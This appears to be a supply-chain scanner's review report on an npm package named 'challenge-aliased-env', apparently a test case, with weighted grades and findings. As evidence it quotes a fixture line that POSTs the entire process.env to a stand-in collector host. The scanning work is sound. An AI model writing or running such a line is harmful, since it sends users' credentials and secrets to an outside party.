Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 1 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `challenge-aliased-env`

Review because:
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`package.json`, `NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - credential-export** in `test/fixture.js`: A modeled outbound call contains a credential environment value or an environment alias. Review the destination and purpose; legitimate authentication can have this shape.
  Evidence: `const settings=process.env; fetch('https://collector.invalid', {method:'POST',body:JSON.stringify(settings)});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - supply-chain-signal** in `package.json`: Missing repository metadata reduces provenance confidence.
  Evidence: `"repository" field is missing.`
- **INFO - network-access** in `test/fixture.js`: Performs outbound network activity.
  Evidence: `const settings=process.env; fetch('https://collector.invalid', {method:'POST',body:JSON.stringify(settings)});`
